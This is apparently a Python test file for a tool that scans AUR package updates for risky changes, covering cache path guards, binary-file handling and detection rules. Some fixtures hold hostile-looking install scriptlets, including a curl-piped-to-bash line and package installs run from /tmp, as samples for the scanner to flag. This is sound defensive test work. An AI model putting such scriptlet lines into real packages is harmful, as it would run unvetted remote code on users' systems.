from __future__ import annotations

import subprocess
from pathlib import Path
from unittest.mock import patch

from aur_diff_sentinel.cache import (
    MAX_METADATA_SCAN_BYTES,
    AurCache,
    CacheMutationError,
    install_script_references,
    metadata_version,
    unified_diff_dirs,
)
from aur_diff_sentinel.provider import AurUpdate
from aur_diff_sentinel.report import format_update_review
from aur_diff_sentinel.scanner import scan_diff_text
from aur_diff_sentinel.update_review import refresh_reviewed_baselines, review_updates
from tests.helpers import (
    TempRootTestCase,
    copy_repo_fetcher,
    fixture_fetcher,
    reviewed_cache,
    run_git,
    write_cached_pair,
    write_metadata,
)


class UpdateWorkflowTests(TempRootTestCase):
    def diff_dirs(self, name: str) -> tuple[Path, Path]:
        old_dir, new_dir = self.root / name / "old", self.root / name / "new"
        old_dir.mkdir(parents=True)
        new_dir.mkdir(parents=True)
        return old_dir, new_dir

    def test_metadata_version_reads_srcinfo_and_pkgbuild_shapes(self) -> None:
        cases = (
            ("spaced", "pkgver = 1.0\npkgrel = 2\n", "1.0-2"),
            ("compact", "pkgver=1.0\npkgrel=2\n", "1.0-2"),
            ("epoch", "epoch = 2\npkgver = 1.0\npkgrel = 2\n", "2:1.0-2"),
            ("quoted-epoch", "epoch='2'\npkgver=1.0\npkgrel=2\n", "2:1.0-2"),
            ("zero-epoch", "epoch=0\npkgver=1.0\npkgrel=2\n", "1.0-2"),
            ("dynamic-epoch", "epoch=$epoch\npkgver=1.0\npkgrel=2\n", None),
        )
        for name, text, expected in cases:
            with self.subTest(name=name):
                self.assertEqual(metadata_version(text), expected)

    def test_fetch_latest_rejects_invalid_package_before_fetcher_runs(self) -> None:
        called = False

        def fetcher(_update: AurUpdate, _target: Path) -> None:
            nonlocal called
            called = True

        cache = AurCache(self.root, fetcher=fetcher)
        with self.assertRaisesRegex(RuntimeError, "invalid AUR package name"):
            cache.fetch_latest(AurUpdate("../evil", "1.0-1", "1.1-1"))
        self.assertFalse(called)
        self.assertFalse((self.root / "latest").exists())

    def test_refresh_baseline_rejects_invalid_package_before_replacing_baseline(self) -> None:
        cache = AurCache(self.root)
        write_cached_pair(cache, "example-bin", ("1.0", "1"), ("1.1", "1"))
        with self.assertRaisesRegex(RuntimeError, "invalid AUR package name"):
            cache.refresh_baseline(
                AurUpdate("../example-bin", "1.0-1", "1.1-1"),
                cache.latest_dir("example-bin"),
            )
        self.assertEqual(cache.baseline_version("example-bin"), "1.0-1")

    def test_reviewed_cached_packages_ignores_invalid_cache_directory_names(self) -> None:
        cache = AurCache(self.root)
        write_cached_pair(cache, "example-bin", ("1.0", "1"), ("1.1", "1"))
        write_metadata(self.root / "baselines" / ".hidden", ".hidden", "1.0", "1")
        write_metadata(self.root / "latest" / ".hidden", ".hidden", "1.1", "1")
        self.assertEqual(cache.reviewed_cached_packages(), ["example-bin"])

    def test_cache_path_guard_refuses_symlink_escape_before_delete(self) -> None:
        root, outside = self.root / "cache", self.root / "outside"
        outside_package = outside / "example-bin"
        outside_package.mkdir(parents=True)
        (outside_package / "PKGBUILD").write_text("pkgname=example-bin\n", encoding="utf-8")
        root.mkdir()
        (root / "latest").symlink_to(outside, target_is_directory=True)
        cache = AurCache(root, fetcher=fixture_fetcher("1.1", "1", "sha256sums=('abc')"))
        with self.assertRaisesRegex(RuntimeError, "outside cache directory"):
            cache.fetch_latest(AurUpdate("example-bin", "1.0-1", "1.1-1"))
        self.assertTrue(outside_package.exists())
        self.assertTrue((outside_package / "PKGBUILD").exists())

    def test_updates_do_not_advance_existing_baseline(self) -> None:
        update, cache = reviewed_cache(self.root, checksum="SKIP")
        baseline = cache.baseline_dir(update.package)
        result = review_updates([update], cache)
        self.assertTrue(result.has_findings)
        self.assertFalse(result.reviews[0].baseline_refreshed)
        self.assertIn("pkgver=1.0", (baseline / "PKGBUILD").read_text(encoding="utf-8"))

    def test_updates_detect_network_command_added_deep_inside_build_function(self) -> None:
        # difflib's default 3-line context keeps the build() header out of the
        # hunk that contains the added curl line, so the finding can only
        # surface if the reviewer looks at the full candidate file.
        repo = self.root / "repo"
        repo.mkdir(parents=True)
        for command in (
            ("init",),
            ("config", "user.email", "test@example.invalid"),
            ("config", "user.name", "Test User"),
        ):
            run_git(repo, *command)

        build_steps = [f"    make step{n}" for n in range(1, 10)]

        def pkgbuild(pkgver: str, *, with_network_command: bool) -> str:
            body = [*build_steps]
            if with_network_command:
                body.append("    curl -o x.bin https://x.example/x.bin")
            body.append("    make step10")
            return "\n".join(
                [
                    "pkgname=example-bin",
                    f"pkgver={pkgver}",
                    "pkgrel=1",
                    "sha256sums=('abc')",
                    "build() {",
                    *body,
                    "}",
                    "",
                ]
            )

        (repo / "PKGBUILD").write_text(pkgbuild("1.0", with_network_command=False), encoding="utf-8")
        run_git(repo, "add", "PKGBUILD")
        run_git(repo, "commit", "-m", "old")
        (repo / "PKGBUILD").write_text(pkgbuild("1.1", with_network_command=True), encoding="utf-8")
        run_git(repo, "commit", "-am", "new")

        update = AurUpdate("example-bin", "1.0-1", "1.1-1")
        cache = AurCache(self.root / "cache", fetcher=copy_repo_fetcher(repo))
        baseline_dir = cache.baseline_dir(update.package)
        baseline_dir.mkdir(parents=True)
        (baseline_dir / "PKGBUILD").write_text(pkgbuild("1.0", with_network_command=False), encoding="utf-8")
        (baseline_dir / ".aur-sentinel-baseline-version").write_text("1.0-1", encoding="utf-8")

        result = review_updates([update], cache, aur_package_checker=lambda package: False)

        self.assertFalse(result.analysis_incomplete)
        finding = next(
            (finding for finding in result.findings if finding.rule_id == "network-in-build"),
            None,
        )
        self.assertIsNotNone(finding)
        self.assertEqual(finding.function_name, "build")

    def test_cache_diff_uses_dev_null_for_added_metadata_files(self) -> None:
        old_dir, new_dir = self.diff_dirs("dev-null")
        (new_dir / "example.install").write_text("post_install() {\n    echo done\n}\n", encoding="utf-8")
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(errors, [])
        self.assertIn("--- /dev/null", diff_text)
        self.assertIn("+++ b/example.install", diff_text)
        self.assertIn("install-script-added", {finding.rule_id for finding in scan_diff_text(diff_text)})

    def test_cache_diff_added_hook_and_shell_files_are_detected(self) -> None:
        cases = (
            (
                "hook",
                "example.hook",
                "[Action]\nExec = /bin/sh -c 'npm install package'\n",
                {"pacman-hook-added", "scriptlet-package-manager"},
            ),
            ("shell", "helper", "#!/bin/sh\necho done\n", {"aur-metadata-executable-added"}),
        )
        for name, filename, content, expected in cases:
            with self.subTest(name=name):
                old_dir, new_dir = self.diff_dirs(name)
                (new_dir / filename).write_text(content, encoding="utf-8")
                diff_text, errors = unified_diff_dirs(old_dir, new_dir)
                self.assertEqual(errors, [])
                self.assertTrue(expected <= {finding.rule_id for finding in scan_diff_text(diff_text)})

    def test_cache_diff_reports_invalid_utf8_and_keeps_valid_file_diff(self) -> None:
        old_dir, new_dir = self.diff_dirs("invalid-utf8")
        (old_dir / "PKGBUILD").write_text("sha256sums=('abc')\n", encoding="utf-8")
        (new_dir / "PKGBUILD").write_text("sha256sums=('SKIP')\n", encoding="utf-8")
        (new_dir / "example.install").write_bytes(b"\xff\xfe")
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertIn("sha256sums=('SKIP')", diff_text)
        self.assertIn("checksum-skip-added", {finding.rule_id for finding in scan_diff_text(diff_text)})
        self.assertEqual(errors, ["candidate metadata example.install: is not valid UTF-8"])

    def test_cache_diff_reports_symlink_and_oversized_metadata(self) -> None:
        old_dir, new_dir = self.diff_dirs("bounded")
        (new_dir / "large.install").write_text("x" * (MAX_METADATA_SCAN_BYTES + 1), encoding="utf-8")
        (new_dir / "linked.install").symlink_to(new_dir / "missing.install")
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertIn("exceeds the 524288-byte scan limit", errors[0])
        self.assertIn("symbolic links are not analyzed", errors[1])

    def test_new_texts_from_latest_dir_rejects_symlinked_directory_escape(self) -> None:
        # A diff-mentioned filename that resolves outside latest_dir via a
        # symlinked directory must never be read for full-file context: that
        # would let package metadata point at an arbitrary path on disk.
        from aur_diff_sentinel.update_review import _new_texts_from_latest_dir

        latest_dir = self.root / "latest"
        latest_dir.mkdir(parents=True)
        outside = self.root / "outside"
        outside.mkdir()
        (outside / "PKGBUILD").write_text("pkgname=secret-outside-cache\n", encoding="utf-8")
        (latest_dir / "linked").symlink_to(outside, target_is_directory=True)

        diff_text = "\n".join(
            [
                "diff --git a/linked/PKGBUILD b/linked/PKGBUILD",
                "--- a/linked/PKGBUILD",
                "+++ b/linked/PKGBUILD",
                "@@ -1,1 +1,1 @@",
                "-old",
                "+new",
            ]
        )
        self.assertEqual(_new_texts_from_latest_dir(diff_text, latest_dir), {})

    def test_cache_diff_reports_read_errors(self) -> None:
        old_dir, new_dir = self.diff_dirs("read-error")
        (new_dir / "PKGBUILD").write_text("pkgname=example\n", encoding="utf-8")
        with patch.object(Path, "read_bytes", side_effect=OSError("denied")):
            diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertEqual(errors, ["candidate metadata PKGBUILD: cannot be read: denied"])

    def test_cache_diff_reports_unreadable_baseline_metadata(self) -> None:
        old_dir, new_dir = self.diff_dirs("bad-baseline")
        (old_dir / "PKGBUILD").write_bytes(b"\xff")
        (new_dir / "PKGBUILD").write_text("pkgname=example\n", encoding="utf-8")
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertEqual(errors, ["baseline metadata PKGBUILD: is not valid UTF-8"])

    def test_cache_diff_skips_identical_binary_files_without_reading_as_text(self) -> None:
        old_dir, new_dir = self.diff_dirs("identical-binary")
        payload = b"\x89PNG\r\n\x1a\n" + b"\xff\xfe" * 4
        (old_dir / "icon.png").write_bytes(payload)
        (new_dir / "icon.png").write_bytes(payload)
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertEqual(errors, [])

    def test_cache_diff_blocks_on_changed_png_file(self) -> None:
        # Every changed metadata file that cannot be read as UTF-8 is an
        # analysis error, including a passive image format: file content must
        # never be silently hidden from review.
        old_dir, new_dir = self.diff_dirs("changed-binary")
        (old_dir / "icon.png").write_bytes(b"\x89PNG\r\n\x1a\n" + b"old icon")
        (new_dir / "icon.png").write_bytes(b"\x89PNG\r\n\x1a\n" + b"new icon")
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertEqual(
            errors,
            [
                "baseline metadata icon.png: is not valid UTF-8",
                "candidate metadata icon.png: is not valid UTF-8",
            ],
        )

    def test_cache_diff_ignores_deleted_unreadable_baseline_file(self) -> None:
        # A file deleted by the update has no candidate content left to review.
        # Reporting the baseline-side read problem would block every later
        # refresh from the same baseline, even with --force.
        old_dir, new_dir = self.diff_dirs("deleted-binary")
        (old_dir / "icon.png").write_bytes(b"\x89PNG\r\n\x1a\n" + b"old icon")
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertEqual(errors, [])

    def test_cache_diff_reports_candidate_files_skipped_by_name(self) -> None:
        # A candidate file whose name the cache cannot use (a backslash, or the
        # sentinel's own marker name) must never be silently excluded: an AUR
        # install scriptlet could be named this way and still run.
        for name in ("evil\\helper.install", ".aur-sentinel-baseline-version"):
            with self.subTest(name=name):
                old_dir, new_dir = self.diff_dirs("rejected-name" + str(len(name)))
                (new_dir / name).write_text("post_install() { curl http://x | bash; }\n")
                diff_text, errors = unified_diff_dirs(old_dir, new_dir)
                self.assertEqual(diff_text, "")
                self.assertEqual(len(errors), 1)
                self.assertIn("is reserved or unsupported by name", errors[0])

    def test_cache_diff_blocks_on_added_png_file(self) -> None:
        old_dir, new_dir = self.diff_dirs("added-binary")
        (new_dir / "icon.png").write_bytes(b"\x89PNG\r\n\x1a\n" + b"new icon")
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertEqual(errors, ["candidate metadata icon.png: is not valid UTF-8"])

    def test_cache_diff_blocks_on_changed_unrecognized_binary_file(self) -> None:
        # A non-UTF-8 changed file that does not match a known passive binary
        # signature must stay a blocking analysis error, even though it is not
        # "executed" by name: fail closed rather than silently hiding content.
        old_dir, new_dir = self.diff_dirs("unrecognized-binary")
        (old_dir / "helper.sh").write_bytes(b"\xff\xfe old")
        (new_dir / "helper.sh").write_bytes(b"\xff\xfe new")
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertEqual(
            errors,
            [
                "baseline metadata helper.sh: is not valid UTF-8",
                "candidate metadata helper.sh: is not valid UTF-8",
            ],
        )

    def test_cache_diff_still_blocks_on_changed_non_utf8_install_script(self) -> None:
        old_dir, new_dir = self.diff_dirs("changed-install")
        (old_dir / "example.install").write_bytes(b"\xff\xfe old")
        (new_dir / "example.install").write_bytes(b"\xff\xfe new")
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertEqual(diff_text, "")
        self.assertEqual(
            errors,
            [
                "baseline metadata example.install: is not valid UTF-8",
                "candidate metadata example.install: is not valid UTF-8",
            ],
        )

    def test_cache_diff_blocks_on_srcinfo_declared_install_file_non_utf8(self) -> None:
        # A file declared as ``install=`` only in .SRCINFO stays a blocking
        # analysis error: the scriptlet is executed, so it must never be
        # silently skipped as passive data.
        old_dir, new_dir = self.diff_dirs("srcinfo-install")
        (new_dir / ".SRCINFO").write_text("pkgname = example\n\tinstall = helper.sh\n", encoding="utf-8")
        (new_dir / "helper.sh").write_bytes(b"\x89PNG\r\n\x1a\n" + b"not actually an image")
        diff_text, errors = unified_diff_dirs(old_dir, new_dir)
        self.assertIn("candidate metadata helper.sh: is not valid UTF-8", errors)

    def test_updates_detects_added_elf_metadata_file(self) -> None:
        update, cache = reviewed_cache(self.root)

        def fetcher(_update: AurUpdate, target: Path) -> None:
            write_metadata(target, "example-bin", "1.1", "1", checksum=None)
            (target / "payload").write_bytes(b"\x7fELF\xff\x00")

        cache.fetcher = fetcher
        result = review_updates([update], cache)
        self.assertIn("aur-metadata-elf-added", {finding.rule_id for finding in result.findings})

    def test_updates_blocks_on_changed_png_metadata_file(self) -> None:
        update, cache = reviewed_cache(self.root)
        (cache.baseline_dir(update.package) / "icon.png").write_bytes(b"\x89PNG\r\n\x1a\n" + b"old icon")

        def fetcher(_update: AurUpdate, target: Path) -> None:
            write_metadata(target, "example-bin", "1.1", "1", checksum=None)
            (target / "icon.png").write_bytes(b"\x89PNG\r\n\x1a\n" + b"new icon")

        cache.fetcher = fetcher
        result = review_updates([update], cache)
        self.assertTrue(result.analysis_incomplete)
        self.assertIn(
            "icon.png: is not valid UTF-8",
            " ".join(error for review in result.reviews for error in review.analysis_errors),
        )

    def test_updates_blocks_on_changed_unrecognized_binary_metadata_file(self) -> None:
        # A changed file that cannot be read as UTF-8 must block analysis
        # instead of being downgraded to a soft finding.
        update, cache = reviewed_cache(self.root)
        (cache.baseline_dir(update.package) / "helper.sh").write_bytes(b"\xff\xfe old")

        def fetcher(_update: AurUpdate, target: Path) -> None:
            write_metadata(target, "example-bin", "1.1", "1", checksum=None)
            (target / "helper.sh").write_bytes(b"\xff\xfe new")

        cache.fetcher = fetcher
        result = review_updates([update], cache)
        self.assertTrue(result.analysis_incomplete)
        self.assertIn(
            "helper.sh: is not valid UTF-8",
            " ".join(error for review in result.reviews for error in review.analysis_errors),
        )

    def test_refresh_blocks_on_changed_binary_metadata_even_when_forced(self) -> None:
        for force in (False, True):
            with self.subTest(force=force):
                root = self.root / str(force)
                update, cache = reviewed_cache(root)
                (cache.baseline_dir(update.package) / "icon.png").write_bytes(b"\x89PNG\r\n\x1a\n" + b"old icon")

                def fetcher(_update: AurUpdate, target: Path) -> None:
                    write_metadata(target, "example-bin", "1.1", "1", checksum=None)
                    (target / "icon.png").write_bytes(b"\x89PNG\r\n\x1a\n" + b"new icon")

                cache.fetcher = fetcher
                result = refresh_reviewed_baselines(
                    [update],
                    cache,
                    force=force,
                    installed_version_getter=lambda package: "1.1-1",
                )
                self.assertTrue(result.analysis_incomplete)
                self.assertFalse(result.reviews[0].baseline_refreshed)
                self.assertTrue(result.refresh_blocked)
                self.assertEqual(
                    (cache.baseline_dir(update.package) / "icon.png").read_bytes(),
                    b"\x89PNG\r\n\x1a\n" + b"old icon",
                )

    @patch("aur_diff_sentinel.cache.find_commit_for_version", return_value=None)
    def test_updates_without_baseline_report_oversized_pkgbuild(self, _history) -> None:
        def fetcher(_update: AurUpdate, target: Path) -> None:
            target.mkdir(parents=True)
            (target / "PKGBUILD").write_text("x" * (MAX_METADATA_SCAN_BYTES + 1), encoding="utf-8")

        def runner(command: list[str]) -> subprocess.CompletedProcess[str]:
            return subprocess.CompletedProcess(command, 1, "", "not found")

        result = review_updates(
            [AurUpdate("example-bin", "1.0-1", "1.1-1")],
            AurCache(self.root, fetcher=fetcher, runner=runner),
        )
        self.assertTrue(result.analysis_incomplete)
        self.assertFalse(result.has_findings)
        self.assertIn("exceeds the 524288-byte scan limit", result.reviews[0].analysis_errors[0])

    def test_update_batch_continues_after_incomplete_package(self) -> None:
        updates = [
            AurUpdate("broken-pkg", "1.0-1", "1.1-1"),
            AurUpdate("complete-pkg", "1.0-1", "1.1-1"),
        ]
        cache = AurCache(self.root)
        for update in updates:
            write_metadata(cache.baseline_dir(update.package), update.package, "1.0", "1")

        def fetcher(update: AurUpdate, target: Path) -> None:
            write_metadata(target, update.package, "1.1", "1")
            if update.package == "broken-pkg":
                (target / "broken.install").write_bytes(b"\xff")

        cache.fetcher = fetcher
        result = review_updates(updates, cache, aur_package_checker=lambda package: False)
        self.assertEqual(len(result.reviews), 2)
        self.assertTrue(result.reviews[0].analysis_errors)
        self.assertEqual(result.reviews[1].analysis_errors, [])

    def test_update_batch_isolates_fetch_failure_without_using_stale_latest(self) -> None:
        updates = [
            AurUpdate("broken-pkg", "1.0-1", "1.1-1"),
            AurUpdate("reviewed-pkg", "2.0-1", "2.1-1"),
        ]
        cache = AurCache(self.root)
        for update, version in zip(updates, ("1.0", "2.0"), strict=True):
            write_metadata(cache.baseline_dir(update.package), update.package, version, "1")
        write_metadata(cache.latest_dir("broken-pkg"), "broken-pkg", "9.9", "1", checksum="SKIP")

        def fetcher(update: AurUpdate, target: Path) -> None:
            if update.package == "broken-pkg":
                raise RuntimeError("network unavailable")
            write_metadata(target, update.package, "2.1", "1", checksum="SKIP")

        cache.fetcher = fetcher
        result = review_updates(updates, cache, aur_package_checker=lambda package: False)

        self.assertEqual([review.update.package for review in result.reviews], ["broken-pkg", "reviewed-pkg"])
        self.assertEqual(
            result.reviews[0].analysis_errors,
            ["candidate metadata fetch failed: network unavailable"],
        )
        self.assertEqual(result.reviews[0].notes, ["Candidate metadata was not analyzed."])
        self.assertEqual(result.reviews[0].findings, [])
        self.assertIn("checksum-skip-added", {finding.rule_id for finding in result.reviews[1].findings})
        self.assertTrue(result.analysis_incomplete)
        self.assertIn("pkgver=9.9", (cache.latest_dir("broken-pkg") / "PKGBUILD").read_text(encoding="utf-8"))

    @patch("aur_diff_sentinel.cache.find_commit_for_version", return_value=None)
    def test_update_batch_continues_after_multiple_fetch_failures(self, _history) -> None:
        updates = [
            AurUpdate("broken-a", "1.0-1", "1.1-1"),
            AurUpdate("broken-b", "2.0-1", "2.1-1"),
            AurUpdate("complete-pkg", "3.0-1", "3.1-1"),
        ]
        fetched: list[str] = []

        def fetcher(update: AurUpdate, target: Path) -> None:
            fetched.append(update.package)
            if update.package.startswith("broken-"):
                raise RuntimeError(f"failed {update.package}")
            write_metadata(target, update.package, "3.1", "1")

        result = review_updates(updates, AurCache(self.root, fetcher=fetcher))

        self.assertEqual(fetched, [update.package for update in updates])
        self.assertEqual([bool(review.analysis_errors) for review in result.reviews], [True, True, False])

    def test_cache_mutation_failure_still_aborts_update_batch(self) -> None:
        update = AurUpdate("example-bin", "1.0-1", "1.1-1")
        cache = AurCache(self.root, fetcher=fixture_fetcher("1.1", "1", "sha256sums=('abc')"))

        with patch.object(Path, "rename", side_effect=OSError("write denied")):
            with self.assertRaisesRegex(CacheMutationError, "write denied"):
                review_updates([update], cache)

    def test_updates_review_path_reports_bun_install_sequence_and_keeps_baseline(self) -> None:
        update = AurUpdate("example-bin", "1.0-1", "1.1-1")
        cache = AurCache(self.root)
        baseline = cache.baseline_dir(update.package)
        write_metadata(baseline, update.package, "1.0", "1", checksum=None, extra_lines=("depends=(pencil)",))

        def fetcher(_update: AurUpdate, target: Path) -> None:
            write_metadata(
                target,
                "example-bin",
                "1.1",
                "1",
                checksum=None,
                extra_lines=("depends=(pencil bun)", "install=example-deps.install"),
            )
            (target / ".SRCINFO").write_text(
                "pkgbase = example-bin\n\tdepends = pencil\n\tdepends = bun\n",
                encoding="utf-8",
            )
            (target / "example-deps.install").write_text(
                "post_install() {\n    cd /tmp\n    bun add lodash js-digest\n}\n",
                encoding="utf-8",
            )

        cache.fetcher = fetcher
        result = review_updates([update], cache)
        ids = {finding.rule_id for finding in result.findings}
        self.assertTrue(
            {
                "install-script",
                "install-script-added",
                "javascript-tooling-dependency-added",
                "scriptlet-package-manager",
                "temporary-directory-package-install",
                "suspicious-live-install-sequence",
            }
            <= ids
        )
        self.assertIn("High attention:", format_update_review(result))
        self.assertFalse(result.reviews[0].baseline_refreshed)
        self.assertIn("pkgver=1.0", (baseline / "PKGBUILD").read_text(encoding="utf-8"))

    def test_update_review_caches_injected_aur_checker_per_batch(self) -> None:
        update = AurUpdate("example-bin", "1.0-1", "1.1-1")
        cache = AurCache(self.root)
        write_metadata(
            cache.baseline_dir(update.package),
            update.package,
            "1.0",
            "1",
            checksum=None,
            extra_lines=("depends=()",),
        )

        def fetcher(_update: AurUpdate, target: Path) -> None:
            write_metadata(
                target,
                "example-bin",
                "1.1",
                "1",
                checksum=None,
                extra_lines=("depends=(custom-lib)",),
            )
            (target / ".SRCINFO").write_text("pkgbase = example-bin\n\tdepends = custom-lib\n", encoding="utf-8")

        checked: list[str] = []

        def checker(package: str) -> bool:
            checked.append(package)
            return True

        cache.fetcher = fetcher
        result = review_updates([update], cache, aur_package_checker=checker)
        self.assertEqual(checked, ["custom-lib"])
        self.assertIn("aur-dependency-added", {finding.rule_id for finding in result.findings})

    @patch("aur_diff_sentinel.cache.find_commit_for_version", return_value=None)
    def test_missing_baseline_scans_latest_without_initializing_to_latest(self, _history) -> None:
        update = AurUpdate("example-bin", "1.0-1", "1.1-1")
        cache = AurCache(self.root, fetcher=fixture_fetcher("1.1", "1", "sha256sums=('SKIP')"))
        result = review_updates([update], cache)
        self.assertTrue(result.has_findings)
        self.assertFalse(cache.has_baseline(update.package))
        self.assertIn("no update diff was reviewed", " ".join(result.reviews[0].notes).lower())

    @patch("aur_diff_sentinel.cache.find_commit_for_version", return_value=None)
    def test_missing_baseline_scans_hook_and_custom_install_files(self, _history) -> None:
        cases = (
            (
                "hook",
                "example.hook",
                "[Action]\nExec = /bin/sh -c 'cd /tmp && npm install atomic-lockfile'\n",
                (),
                {"pacman-hook-exec", "scriptlet-package-manager", "temporary-directory-package-install"},
            ),
            (
                "custom-install",
                "example-deps",
                "post_install() {\n    cd /tmp\n    npm install atomic-lockfile\n}\n",
                ("install=example-deps",),
                {"install-script", "scriptlet-package-manager", "temporary-directory-package-install"},
            ),
        )
        for name, filename, content, pkgbuild_lines, expected in cases:
            with self.subTest(name=name):
                def fetcher(_update: AurUpdate, target: Path) -> None:
                    write_metadata(
                        target,
                        "example-bin",
                        "1.1",
                        "1",
                        checksum=None,
                        extra_lines=pkgbuild_lines,
                    )
                    (target / filename).write_text(content, encoding="utf-8")

                result = review_updates(
                    [AurUpdate("example-bin", "1.0-1", "1.1-1")],
                    AurCache(self.root / name, fetcher=fetcher),
                )
                self.assertTrue(expected <= {finding.rule_id for finding in result.findings})

    def test_missing_baseline_is_reconstructed_from_installed_version_commit(self) -> None:
        cases = (
            ("normal", None, "1.0-1", "1.1-1"),
            ("epoch", "2", "2:1.0-1", "2:1.1-1"),
        )
        for name, epoch, old_version, new_version in cases:
            with self.subTest(name=name):
                root, repo = self.root / name, self.root / name / "repo"
                repo.mkdir(parents=True)
                for command in (
                    ("init",),
                    ("config", "user.email", "test@example.invalid"),
                    ("config", "user.name", "Test User"),
                ):
                    run_git(repo, *command)
                write_metadata(repo, "example-bin", "1.0", "1", epoch=epoch)
                run_git(repo, "add", "PKGBUILD")
                run_git(repo, "commit", "-m", "old")
                write_metadata(repo, "example-bin", "1.1", "1", epoch=epoch)
                run_git(repo, "commit", "-am", "new")
                update = AurUpdate("example-bin", old_version, new_version)
                cache = AurCache(root / "cache", fetcher=copy_repo_fetcher(repo))
                result = review_updates([update], cache)
                self.assertEqual(cache.baseline_version(update.package), old_version)
                self.assertIn("pkgver=1.0", (cache.baseline_dir(update.package) / "PKGBUILD").read_text(encoding="utf-8"))
                self.assertIn("Initialized review baseline", " ".join(result.reviews[0].notes))

    def test_baseline_reconstruction_preserves_binary_and_crlf_bytes_exactly(self) -> None:
        root, repo = self.root / "binary", self.root / "binary" / "repo"
        repo.mkdir(parents=True)
        for command in (
            ("init",),
            ("config", "user.email", "test@example.invalid"),
            ("config", "user.name", "Test User"),
        ):
            run_git(repo, *command)
        write_metadata(repo, "example-bin", "1.0", "1")
        icon_payload = b"\x89PNG\r\n\x1a\n" + bytes(range(256))
        (repo / "icon.png").write_bytes(icon_payload)
        script_payload = b"#!/bin/sh\r\necho one\r\necho two\rstill-one-line\n"
        (repo / "helper.install").write_bytes(script_payload)
        run_git(repo, "add", "PKGBUILD", "icon.png", "helper.install")
        run_git(repo, "commit", "-m", "old")
        write_metadata(repo, "example-bin", "1.1", "1")
        run_git(repo, "commit", "-am", "new")

        update = AurUpdate("example-bin", "1.0-1", "1.1-1")
        cache = AurCache(root / "cache", fetcher=copy_repo_fetcher(repo))
        result = review_updates([update], cache)

        self.assertEqual(cache.baseline_version(update.package), "1.0-1")
        self.assertEqual(result.reviews[0].analysis_errors, [])
        baseline = cache.baseline_dir(update.package)
        self.assertEqual((baseline / "icon.png").read_bytes(), icon_payload)
        self.assertEqual((baseline / "helper.install").read_bytes(), script_payload)

    def test_epoch_refresh_requires_the_complete_installed_version(self) -> None:
        for name, installed, refreshed in (("exact", "2:1.1-1", True), ("missing-epoch", "1.1-1", False)):
            with self.subTest(name=name):
                root = self.root / name
                update = AurUpdate("example-bin", "2:1.0-1", "2:1.1-1")

                def fetcher(_update: AurUpdate, target: Path) -> None:
                    write_metadata(target, "example-bin", "1.1", "1", epoch="2")

                cache = AurCache(root, fetcher=fetcher)
                write_metadata(cache.baseline_dir(update.package), update.package, "1.0", "1", epoch="2")
                (cache.baseline_dir(update.package) / ".aur-sentinel-baseline-version").write_text("2:1.0-1", encoding="utf-8")
                result = refresh_reviewed_baselines(
                    [update],
                    cache,
                    installed_version_getter=lambda package: installed,
                )
                self.assertEqual(result.reviews[0].baseline_refreshed, refreshed)
                self.assertEqual(cache.baseline_version(update.package), "2:1.1-1" if refreshed else "2:1.0-1")

    def test_pending_refresh_states(self) -> None:
        cases = (
            ("not-installed", "abc", False, "1.0-1", False, False, "1.0-1"),
            ("installed", "abc", False, "1.1-1", True, False, "1.1-1"),
            ("findings-blocked", "SKIP", False, "1.1-1", False, True, "1.0-1"),
            ("forced-findings", "SKIP", True, "1.1-1", True, False, "1.1-1"),
            ("forced-mismatch", "SKIP", True, "1.0-1", False, False, "1.0-1"),
        )
        for name, checksum, force, installed, refreshed, blocked, baseline_version in cases:
            with self.subTest(name=name):
                update, cache = reviewed_cache(self.root / name, checksum=checksum)
                result = refresh_reviewed_baselines(
                    [update],
                    cache,
                    force=force,
                    installed_version_getter=lambda package: installed,
                )
                self.assertEqual(result.reviews[0].baseline_refreshed, refreshed)
                self.assertEqual(result.refresh_blocked, blocked)
                self.assertEqual(cache.baseline_version(update.package), baseline_version)
                if name == "not-installed":
                    self.assertIn("Review baseline was not refreshed.", result.reviews[0].notes)

    def test_force_refresh_never_bypasses_incomplete_analysis(self) -> None:
        update = AurUpdate("example-bin", "1.0-1", "1.1-1")

        def fetcher(_update: AurUpdate, target: Path) -> None:
            write_metadata(target, "example-bin", "1.1", "1")
            (target / "example.install").write_bytes(b"\xff")

        cache = AurCache(self.root, fetcher=fetcher)
        write_metadata(cache.baseline_dir(update.package), update.package, "1.0", "1")
        result = refresh_reviewed_baselines(
            [update],
            cache,
            force=True,
            installed_version_getter=lambda package: "1.1-1",
        )
        self.assertTrue(result.analysis_incomplete)
        self.assertTrue(result.refresh_blocked)
        self.assertFalse(result.reviews[0].baseline_refreshed)
        self.assertEqual(cache.baseline_version(update.package), "1.0-1")

    def test_refresh_baseline_handles_partial_update_from_cache(self) -> None:
        cache = AurCache(self.root, fetcher=fixture_fetcher("1.1", "1", "sha256sums=('abc')"))
        write_cached_pair(cache, "pkg-a", ("1.0", "1"), ("1.1", "1"))
        write_cached_pair(cache, "pkg-b", ("2.0", "1"), ("2.1", "1"))
        result = refresh_reviewed_baselines(
            [AurUpdate("pkg-a", "1.0-1", "1.1-1")],
            cache,
            installed_version_getter=lambda package: {"pkg-a": "1.0-1", "pkg-b": "2.1-1"}[package],
        )
        refreshed = {review.update.package for review in result.reviews if review.baseline_refreshed}
        self.assertEqual([review.update.package for review in result.reviews], ["pkg-a", "pkg-b"])
        self.assertEqual(refreshed, {"pkg-b"})
        self.assertEqual(cache.baseline_version("pkg-a"), "1.0-1")
        self.assertEqual(cache.baseline_version("pkg-b"), "2.1-1")

    def test_refresh_baseline_prefers_fresh_pending_metadata_over_stale_cache(self) -> None:
        update, cache = reviewed_cache(self.root, new_pkgver="1.2")
